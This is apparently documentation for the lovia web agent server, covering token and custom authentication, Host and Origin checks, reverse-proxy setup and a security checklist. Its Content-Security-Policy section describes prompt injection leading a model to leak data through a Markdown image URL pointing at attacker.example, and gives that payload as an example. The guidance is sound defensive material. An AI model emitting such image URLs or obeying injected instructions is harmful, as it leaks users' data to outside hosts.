# Authentication and security

Who may reach a served app, and what to check before others use it. For
running it in production — workers, backups, reverse-proxy limits — see
[Deployment](deployment.md).

> lovia web's authentication keeps out other web sites and other machines,
> and with a token the machine's other users too. It does not isolate the
> programs that run as your own OS user, and the agent's own commands are
> among them. To keep the agent away from the server that runs it, run the
> agent in Docker or a [remote workspace](workspace.md#remote-workspaces).

## What it keeps out

| Who | Default (loopback, no token) | `--token` / `LOVIA_WEB_TOKEN` | `auth=` |
| --- | --- | --- | --- |
| Another machine | Kept out: only loopback is bound, and a non-loopback bind without credentials refuses to start | Kept out | Yours to decide |
| Another web site in your browser (DNS rebinding, a cross-site POST) | Kept out: the `Host` and `Origin` checks below | Kept out: the token's cookie is `SameSite=Strict` | Yours to decide |
| Another OS user on this machine | **Not kept out**: anyone on the machine can connect to a loopback port | Kept out. On a shared machine set `LOVIA_WEB_TOKEN`, not `--token`: every user can read a command line in `ps` | Yours to decide |
| A program running as you, the agent's own shell included | **Not kept out** | **Not kept out**: it can read the command line, `/proc/<pid>/environ` and the browser's cookies | **Not kept out** |

Approval cards and the [workspace modes](workspace.md#modes) are there to
catch the agent's mistakes. They are features of the product, not a security
boundary against the agent: a model set on it can reach this server's API
from its own shell, as any program of yours can. The workspace baseline keeps
the agent's file tools out of the common browsers' profiles and lovia's own
secrets, which raises the bar, but like every such rule it can be worked
around. For real isolation, run the agent's commands elsewhere: in Docker or
on another machine ([remote workspaces](workspace.md#remote-workspaces)).

## Authentication

Loopback binds need no credentials. `serve()` is safe by default beyond that:
an Agent served on a non-loopback host gets a generated token, printed once
together with a ready `/?token=...` UI link, and an app built with neither
`token` nor `auth` is refused there. The business API is never exposed
anonymously on a non-loopback address.

On loopback with no token, the API answers this machine's own address alone:
a request whose `Host` is not `localhost`, a loopback address or a
`*.localhost` name gets a 403 (`local_origin_required`). That is what stops a
web page whose domain was pointed at `127.0.0.1` (DNS rebinding) from
starting runs or reading files.

Nor does it answer another site's page. A page can make the browser send
requests no CORS preflight stops — a POST without a body (stop a run, run a
schedule now), a form upload — and the browser names the page in the
`Origin` header. A request whose `Origin` is not this server's own address
(host and port), nor a name below or one of the
[`cors_origins`](web-server.md#create_app-and-serve), gets the same 403 before
its body is read. That covers a page served from another port of this
machine too (`http://localhost:3000`). `curl`, scripts and extensions'
`ctx.api` send no `Origin` and are not affected. Reading an answer was never
possible: the server sends no CORS headers. Nor can another site frame the
page (`Content-Security-Policy: frame-ancestors 'self'`) and steer your
clicks onto its buttons.

A reverse proxy that forwards the public `Host` (Caddy by default, nginx with
`proxy_set_header Host $host`) is told apart from such a page by naming what
it forwards under — a domain or an address, repeatable:

```python
serve(app, allowed_hosts=["chat.example.com"])   # or: lovia web --allowed-host chat.example.com
```

Name it under nginx's default too (which forwards the upstream's `Host`):
the browser's `Origin` is still the public name, and the page's changes need
it. This is not authentication: anyone who reaches the proxy under that name
gets in, so the proxy signs people in. An app with a `token` or `auth` is not
checked at all. The checks are `serve()`'s (and `lovia web`'s): an unguarded
app you run or mount yourself is not checked either.

```python
serve(create_app(agent, token="s3cret"), host="0.0.0.0")   # fixed token
serve(agent, host="0.0.0.0")                                # generated + printed
```

The token guards every API route of lovia's. A route you add takes the same
check with `dependencies=[Depends(require_token("s3cret"))]`
(`from lovia.web import require_token`).
`/healthz`, `/api/docs`, `/api/openapi.json`, the UI shell, and static assets
remain public. The apps `lovia web` builds also answer the probe at `/health`
(an `--app` app is served as built). Clients can supply the token in two ways:

- **Plain API requests and chat SSE** send
  `Authorization: Bearer <token>`. Chat streams use `fetch`, so headers work.
- **The bundled UI** stores the token in a cookie. `/api/events` uses
  `EventSource`, which cannot set custom headers, so it authenticates with the
  cookie; `<img>` previews and download links use it too. The UI reads the
  token from a `/?token=...` link or asks for it after a 401.

For sessions, OAuth, or per-user identity, replace the built-in check with any
FastAPI dependency — it guards the same routes:

```python
async def my_auth(request: Request) -> None:
    if not valid(request):
        raise HTTPException(status_code=401)

serve(create_app(agent, auth=my_auth), host="0.0.0.0")
```

It guards exactly what the token would, which has four consequences:

- **The bundled UI needs a cookie.** `EventSource`, `<img>` previews, and
  download links cannot send custom headers, so a dependency that reads only
  `Authorization` locks them out. Accept your session cookie as well.
- **Routes you add are yours to guard.** Include them with
  `dependencies=[Depends(my_auth)]`. The UI shell and `/api/docs` stay
  public; to gate the whole site, use middleware or your reverse proxy.
- **It runs before the body is read**, so a refused request's body never is. A
  dependency that needs it (to check a signature) uses `await request.body()`,
  not `request.stream()` or a `Body()` parameter. On an
  [extension's](web-settings.md#extensions) routes it runs twice: once ahead of the
  body, once as the routes' own dependency.
- **A front end on another origin** that authenticates with cookies needs
  credentialed CORS, which `cors_origins` does not enable (see below).

For that cross-origin case, leave `cors_origins` unset and add the middleware
yourself:

```python
from fastapi.middleware.cors import CORSMiddleware

app = create_app(agent, auth=my_auth)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["https://chat.example.com"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)
```

If the two origins are different *sites* (not just subdomains of one), the
cookie must be `SameSite=None`, so defend against CSRF yourself: several
endpoints (cancel, run a schedule now, upload) are body-less or multipart
POSTs — "simple" requests that skip the CORS preflight. The token cookie is
`SameSite=Strict` and unaffected.

**Signing in.** The bundled page can't show your login form, so tell it where
the form lives. With `ui=ChatUI(login_url="/login?next={next}")`, an API call
your dependency answers with 401 sends the browser there, `{next}` replaced by
the URL-encoded path (and query) of the current page. Without `login_url` the
page only says the user is signed out. A burst of 401s acts once, and the
token check's own 401 (code `server_token`) keeps its token prompt.

**Signing out.** The page keeps its UI state in the browser — unsent drafts
and attachments, panel layout, preferences — under `localStorage` and
`sessionStorage` keys that all start with `lovia-`. On a shared browser, have
your own sign-out clear them before it leaves the page:

```js
for (const store of [localStorage, sessionStorage])
  for (const key of Object.keys(store)) if (key.startsWith('lovia-')) store.removeItem(key);
```

`create_app()` alone enables no authentication; under another ASGI server,
pass `token` or `auth` yourself. `serve()` only judges apps built by
`create_app()` — an app of your own, one that mounts a lovia app say, keeps
its own middleware and is run as is.

### lovia web on this machine

`lovia web` with no token, `lovia web --app`, and `serve(app)` on loopback
answer any browser at `http://127.0.0.1:5683`, and any script or `curl`
without credentials. Nothing is asked and nothing is stored: no cookie, no
pairing. That is the first two rows of the table above, and no more: every
program you run can call the API too.

- **On a machine others use too**, set a token, and set it in the
  environment: `LOVIA_WEB_TOKEN=… lovia web`. A `--token` is on the command
  line, which every user of the machine can read in `ps`. The browser asks
  for it once (or opens through the `/?token=…` link) and keeps it in a
  `SameSite=Strict` cookie; scripts send `Authorization: Bearer <token>`.
- **Behind a reverse proxy** with no token, name the address people open:
  `--allowed-host chat.example.com` (above). The proxy is what signs people
  in.
- **To keep the agent out of the API**, run its commands in Docker or on
  another machine: neither a token nor `auth=` stops a program running as
  you.

## Serving under a path prefix

Behind a reverse proxy that serves the app at `/lovia/` and strips the prefix
before forwarding, tell uvicorn the prefix:

```nginx
location /lovia/ {
    proxy_pass http://127.0.0.1:5683/;   # the trailing slash strips /lovia
}
```

```python
serve(app, root_path="/lovia")           # or: lovia web --root-path /lovia
```

The page takes the prefix from each request, so its assets, API calls, event
stream, and token cookie all stay under it; two instances under one host keep
separate tokens. Asset URLs carry no scheme or host, so a proxy that
terminates TLS never turns them into blocked `http://` loads. The server
itself still answers at the root: open the page through the proxy.

To host a `create_app()` app inside an existing FastAPI app instead, mount it
([HTTP API](http-api.md#mounting-a-create_app-app)); the prefix works the same
way.

## Security checklist

- An unguarded app on loopback answers every program on the machine, the
  agent's shell included, and every user of it: on a shared machine set
  `LOVIA_WEB_TOKEN`. Neither a token nor `auth=` keeps out a program running
  as the server's user; run the agent's commands in Docker or a remote
  workspace for that.
- Keep `host="127.0.0.1"` for personal use; non-loopback binds are
  token-guarded automatically, but the token then protects everything —
  treat it like a password.
- Restrict or disable writable Workspace access for untrusted users: anyone
  holding the token can make the agent edit files or run shell commands.
- Configure `suspend_after` so unanswered approvals suspend their runs instead of occupying capacity.
- Use one worker and back up the SQLite database.
- For real multi-user exposure add TLS, per-user auth (`auth=`), and rate
  limiting — a shared token is single-user security.
- An approval card is answered by whoever is chatting, so on a service for
  other people `ask` means `allow`: make access outside the workspace a
  `deny` and keep secrets off the file system the agent can reach (see
  [Workspace](workspace.md#modes)).
- The Files panel reads what the chat's mode reads without asking: in
  `coding` and `trusted` that includes files outside the root (the baseline's
  credential stores and `denied_paths` aside), so anyone with the page can
  open them there, as they could by asking the agent.
- lovia's home keeps three things from the agent's file tools in every mode,
  wherever `--home` puts it: `config.json` (the API keys), the record of
  which project MCP servers are on, and the extension trees
  (`extensions/`, `dev-extensions/`), whose code lovia runs as itself and
  whose data holds the extensions' tokens. They are neither read nor
  written; an `AGENTS.md` that links into one is not loaded, nor is a skill
  that leads into the extension trees.
- With [`create_app(settings_dir=)`](web-server.md#models-from-settings),
  that directory's `config.json` holds the API keys in plain text, and
  anyone who can use the page can change the models. Only a `settings_dir`
  inside an agent's local workspace is refused. The workspace baseline
  protects `~/.lovia/config.*` alone, so elsewhere the file is like any other
  outside the root: `coding` mode's file tools read it without asking, and a
  shell command can read any file the server's account can. Keep
  `settings_dir` away from what the agent works on and treat the file as a
  secret.
- The chat page sets no Content-Security-Policy, so your blocks and extension
  scripts may embed iframes from other sites. Untrusted content lovia renders
  (`html` pages, the Files panel's HTML preview) runs in frames that carry
  their own guard: an opaque origin that can't navigate itself away. A policy
  of your own (set at your proxy or in middleware) is inherited by those
  `srcdoc` frames, and the page relies on inline scripts, so its `script-src`
  must allow them; `frame-src` doesn't affect `srcdoc` frames. A starting
  policy is below.

See the complete [Deployment](deployment.md) guide before production use.

### A Content-Security-Policy

The page renders the model's Markdown, and an image there whose address
points at another host is fetched as soon as the reply shows. A model that
read something it shouldn't pass on (a prompt injection in a web page or a
file can ask it to) can put that data in the URL —
`![](https://attacker.example/?d=...)` — and the browser sends it. Links
still need a click; images don't.

The smallest policy that stops this limits where images load from. Put it in
the `head` block:

```html+jinja
{% block head %}
<meta http-equiv="Content-Security-Policy" content="img-src 'self' data: blob:">
{% endblock %}
```

`data:` is needed: the chart export and the stylesheet's icons use it.
lovia's own code shows no `blob:` image today; keeping `blob:` lets an
extension preview a file it holds. The `srcdoc` frames inherit the policy:
an `html` page already allows only `data:` and `blob:` images, but check the
Files panel's HTML preview if your users rely on it, since a previewed page's
images now pass this rule as well.

A stricter policy (a `default-src`, set in the same tag or as a header by
your proxy) must keep allowing what the page and its frames use:

```text
default-src 'self';
script-src 'self' 'unsafe-inline';
style-src 'self' 'unsafe-inline';
img-src 'self' data: blob:;
font-src 'self' data:;
media-src 'self' data: blob:;
connect-src 'self';
object-src 'self'
```

- `'unsafe-inline'` scripts: the theme script at the top of the page, the
  relay script in the frame around each untrusted document, and the `html`
  pages' own scripts. Styles: those frames' `<style>` elements.
- `connect-src 'self'`: the API calls and the `/api/events` stream.
- `object-src 'self'`: the PDF preview is an `<embed>`.
- `font-src data:` and `media-src data: blob:`: what an `html` page's own
  policy allows; leave them out and such a page loses them.
- Mermaid and ECharts load from the app's `/static/` on first use, so
  `'self'` covers them. No `'unsafe-eval'` is needed.
- Add the origins your `ChatUI(scripts=, styles=)` and blocks load from.
- `frame-src` doesn't affect the `srcdoc` frames; set it for your own
  iframes.

Check the browser console for CSP errors after adding one: an extension or
view of yours may need more than this list.

## See also

- [Deployment](deployment.md) — running the server in production
- [Web server](web-server.md) — `create_app()` options, `token` and `auth` among them
- [HTTP API](http-api.md#authentication) — the token on the wire
